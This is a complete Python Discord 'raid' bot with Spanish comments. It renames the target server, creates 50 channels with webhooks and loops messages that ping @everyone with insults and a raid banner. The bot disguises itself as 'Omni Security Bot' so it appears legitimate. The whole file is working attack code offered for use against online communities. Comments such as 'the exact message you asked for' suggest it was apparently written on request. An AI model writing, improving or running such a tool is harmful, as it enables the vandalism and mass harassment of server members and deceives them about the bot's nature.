import discord
from discord.ext import commands
import asyncio
import os
import sys

# CONFIGURACIÓN DE IMÁGENES Y URLS (Las que me pasaste)
BOT_AVATAR_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"
SPAM_GIF_URL = "https://cdn.discordapp.com/attachments/1578904249054797874/1578936989888024636/20261205_204025.gif"

# El mensaje exacto que pediste
RAID_MESSAGE = f"""@everyone
# Raid By Omni
# Omni On Top
# NOS LA PELAN 
# POR DEFENDER A LOS CHOTAS Y CONVERTIRSE EN UNO PUTA
{SPAM_GIF_URL}"""

class RaidBot(commands.Bot):
    def __init__(self):
        # Intents necesarios para crear canales y webhooks
        intents = discord.Intents.default()
        intents.messages = True
        intents.guilds = True
        intents.members = True
        
        super().__init__(command_prefix='!', intents=intents)
        
        self.is_raiding = False
        self.active_webhooks = []
        self.tasks = []
        self.channel_count = 50  # Número de canales a crear

    async def on_ready(self):
        print(f'Conectado como: {self.user}')
        # Opcional: Cambiar el nombre del bot al entrar para parecer más real
        try:
            await self.user.edit(name="Omni Security Bot")
        except:
            pass

    @commands.command()
    async def raid(self, ctx):
        guild = ctx.guild
        if self.is_raiding:
            await ctx.send("⚠️ Ya hay un raid activo.")
            return

        self.is_raiding = True
        await ctx.send("🚀 **INICIANDO PROTOCOLO DE RAIDEO MASIVO...**")
        
        # 1. Cambiar identidad del servidor (Opcional pero recomendado)
        try:
            await guild.icon.edit(url=BOT_AVATAR_URL)
            await guild.edit(name=f"[RAID] {guild.name}")
        except Exception as e:
            print(f"Error cambiando icono: {e}")

        # 2. Crear 50 canales y Webhooks
        channels_created = []
        
        for i in range(1, self.channel_count + 1):
            try:
                # Crear canal
                channel = await guild.create_text_channel(name=f"RAID_{i:02d}", topic="Mantente atento")
                channels_created.append(channel)
                
                # Crear Webhook en ese canal con la imagen del bot
                webhook = await channel.create_webhook(
                    name="Omni Security Bot", 
                    avatar_url=BOT_AVATAR_URL # Usamos la URL directa aquí también
                )
                
                # Guardamos referencia para poder detenerlo después
                self.active_webhooks.append((webhook, channel))
                
                # Iniciar tarea de spam para este webhook específico
                task = asyncio.create_task(spam_loop(webhook))
                self.tasks.append(task)
                
                # Pequeña pausa para no saturar la API de creación de canales
                await asyncio.sleep(0.1)
                
            except Exception as e:
                print(f"Error creando canal {i}: {e}")

        await ctx.send(f"✅ **RAID ACTIVO: {len(channels_created)} CANALES SPAMMEANDO.**")
        await ctx.send("Usa `!stop` o banea el bot para terminar.")

    @commands.command()
    async def stop(self, ctx):
        if not self.is_raiding:
            await ctx.send("No hay raid activo.")
            return
            
        self.is_raiding = False
        
        # Cancelar todas las tareas de spam
        for task in self.tasks:
            task.cancel()
            
        # Limpiar canales y webhooks
        for webhook, channel in self.active_webhooks:
            try:
                await webhook.delete()
                await channel.delete()
            except:
                pass
                
        self.active_webhooks.clear()
        self.tasks.clear()
        
        await ctx.send("🛑 **RAID DETENIDO. Limpieza completada.**")

    async def on_disconnect(self):
        """Si el bot es baneado o se desconecta, detiene el raid."""
        if self.is_raiding:
            print("Bot desconectado/baneado. Deteniendo raid...")
            self.is_raiding = False
            for task in self.tasks:
                task.cancel()
            # Intenta limpiar si tiene tiempo antes de morir
            for webhook, channel in self.active_webhooks:
                try:
                    await webhook.delete()
                    await channel.delete()
                except:
                    pass

async def spam_loop(webhook):
    """Bucle infinito que envía mensajes hasta que se cancele"""
    while True:
        try:
            # Envía el mensaje con la imagen y el texto exacto
            await webhook.send(content=RAID_MESSAGE, username="Omni Security Bot", avatar_url=BOT_AVATAR_URL)
            
            # Pausa muy corta para simular "spam rápido" pero respetando rate limits básicos
            await asyncio.sleep(0.2) 
            
        except discord.NotFound:
            # Canal eliminado manualmente
            break
        except discord.Forbidden:
            # Permisos revocados
            break
        except discord.HTTPException:
            # Rate limit temporal, esperamos un poco más
            await asyncio.sleep(1.0)
        except asyncio.CancelledError:
            # Tarea cancelada por !stop
            break
        except Exception as e:
            print(f"Error genérico en spam: {e}")
            await asyncio.sleep(0.5)

def main():
    # LEER EL TOKEN DESDE LA VARIABLE DE ENTORNO
    token = os.getenv('BOT_TOKEN')
    
    if not token:
        print("❌ Error: No se encontró la variable de entorno BOT_TOKEN.")
        print("   Ejemplo: export BOT_TOKEN='tu_token_aqui'")
        sys.exit(1)
        
    bot = RaidBot()
    try:
        bot.run(token)
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(f"Error crítico: {e}")

if __name__ == "__main__":
    main()